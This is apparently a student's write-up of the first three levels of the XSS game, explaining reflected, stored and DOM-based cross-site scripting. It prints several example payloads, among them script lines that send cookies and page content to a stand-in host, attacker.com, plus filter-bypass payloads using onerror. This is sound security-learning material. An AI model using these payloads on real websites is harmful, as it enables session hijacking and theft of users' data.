### The website [https://xss-game.appspot.com/Links to an external site.](https://xss-game.appspot.com/) has some interesting XSS challenges.

To start to get familiar with simple XSS methods, do the first 2 levels of the game.

### Level 1 covers **[Reflective XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)**

Reflective XSS occurs when an attacker injects malicious scripts into input fields/URLs. The request is the reflected back to the attacker by the web application. This most commonly happens when user-supplied data is not properly validated before it is echoed back to the user. 

* **Search Bar** 
   * A search bar can reflect the user's query back in the search results without proper input validation. An attacker could craft a malicious URL containing a script. 
   * If the website reflects the query directly onto the search results page without sanitization, the script will be executed when the page loads, showing an alert box with the message `XSS`. 

````
https://vulnerable-website.com/search?q=<script>alert('XSS');</script>
````

* **Contact Form** 
   * A website may have a conduct form where users can input their name, email, and message. If the website reflects the user's input back to them without proper sanitization and attacker could craft a URL with a malicious script in the message field:

````
https://vulnerable-website.com/contact?message=<script>fetch('https://attacker.com/steal-cookies.php?cookie='+document.cookie);</script>
````

* **Error Message** 
   * Sometimes websites mat reflect user input in error messages. For instance, if a website has a login page and reflects the username in an error message when the login fails, and attacker could craft a URL with a malicious username: 

````
https://vulnerable-website.com/login?username=<script>alert('XSS');</script>&password=anything

````

### Level 2 covers **[Stored XSS](https://portswigger.net/web-security/cross-site-scripting/stored)**

Stored XSS occurs when an attacker injects malicious scripts into a website, which is then later executed when other users interact with the affected page. 


* **Comment Section** 
   * If a website does not properly sanitize user input of comment sections, and attacker could submit a comment containing malicious Javascript code such as: 

````
<script>alert('You have been hacked!');</script>
````

* **Profile Page**
   * In a social networking site users are able to have profile pages where they can input personal information including a biography or description, if the website does not properly sanitize this input, an attacker could modify their own profile to include malicious Javascript: 

````
<script>document.location='https://attacker.com/steal-cookies.php?cookie='+document.cookie;</script>
````

* **Message board** 
   * A forum or message board allows users to post messages and replies. If the website fails to sanitize user input an attacker could inject a script into the message. 

````
<script>fetch('https://attacker.com/log-keystrokes.php?keystrokes='+encodeURIComponent(document.body.innerHTML));</script>
````


## Level 1: Hello, world of XSS

This level demonstrates a common cause of cross-site scripting where user input is directly included in the page without proper escaping.

### Method 

* `<script>alert(1)</script>`
  * I executed this into the query box and was able to get the script to pop up!
* `?query=<script>alert(1)</script>`
  * This is what popped into the URL 
  
![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/93819e0c-a32c-425b-9714-3d7baa0ff917)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/fb5c6f39-d36a-4db3-b3b1-f0012d72fe9d)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/34df74c2-c874-4307-b65d-5f0efb518524)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/84b205a6-b371-4481-ab44-cfc8dd9998f2)

### Tips

* When making an alert with text you have to put them in "" so that it is processed as a string 

**Links used:** 

* https://brightsec.com/blog/cross-site-scripting-xss/

## Level 2: Persistence is key

Web applications often keep user data in server-side and, increasingly, client-side databases and later display it to users. No matter where such user-controlled data comes from, it should be handled carefully. This level shows how easily XSS bugs can be introduced in complex apps.

### Method 

* `<img src=“NoFile.gif” onerror=alert("soup!")>`

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/e5ea9a67-21ed-4e17-9d47-01921239ca5c)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/0aaf1e20-0b68-46d0-a163-16cd39cd3fa6)

* `<h1 onerror=alert("soup!")>Good day!<h1>`
  * I tried this again with the header tag to see if I could get it to work and it did! 

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/39694b9f-4ac8-4709-8833-db6b88919b4e)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/c34515ca-294e-4923-94a7-46f83e58db1e)



### Tips
* The reason that you are not able to just do <script></script> in this section is that the simplest forms of blocking of XXS always check for that syntax first. So putting an alert in another tag hides the malicious code and allows you to bypass those simple forms of XXS blockers. 

## Level 3: That sinking feeling 

As you've seen in the previous level, some common JS functions are execution sinks which means that they will cause the browser to execute any scripts that appear in their input. Sometimes this fact is hidden by higher-level APIs which use one of these functions under the hood. The application on this level is using one such hidden sink.

The sink is the reflection point that eventually executes (or helps with execution of) the malicious JavaScript injected through the source. These are usually locations on the DOM or Browser Object that can change and invoke code, or they are JavaScript routines that allow direct JavaScript execution.

* `The Document Object Model (DOM)`
    * Programming interface for web documents
    * Lets code interact with your webpage 
* `The Browser Object Model (BOM)`
   * allows JavaScript to "talk to" the browser.

### Method 

* `'/><script>alert(1)</script>`

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/f60d61b3-622c-4746-9555-7db7c0292974)

First I had to find the part of Javascript that had user-input. You can see below that `num` is user input. I knew this because I knew that the `window.location` object was subject to XXS.  When a user clicks on one of the tabs in the web page, you can see in the URL the the number in changes. So when I am on tab 2 the URL will say `frame#2`. What I had to target was where that number should be. 

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/2fd5045a-3d49-4df8-8540-126f1de184e3)

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/93aa747e-8fca-4b81-9fa6-e932f011c7a7)

* `' onerror="alert(1)";`

This is another way to get the alert! I tried this originally, but I wasn't using the correct escape character.

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/4ed8fbae-bbbc-447e-8580-49da9c15e7fd)


### Tips
* The reason that this worked was because of the `'` that I placed after the #. This broke up the the string with the user input and allowed me to inject my own code into it. 
* You can see in the picture below, the first quotation that is circled needs to be closed, and its closed by the quotation that is being pointed to by the arrow. Putting `'` ends the circled quote and then allows you to put in your own script after that. 

![image](https://github.com/Hsanokklis/2023-2024-Tech-journal/assets/113212665/df30ad60-63a4-4861-a9ac-572f7e45d247)


**Links used:** 
* https://portswigger.net/web-security/cross-site-scripting/dom-based
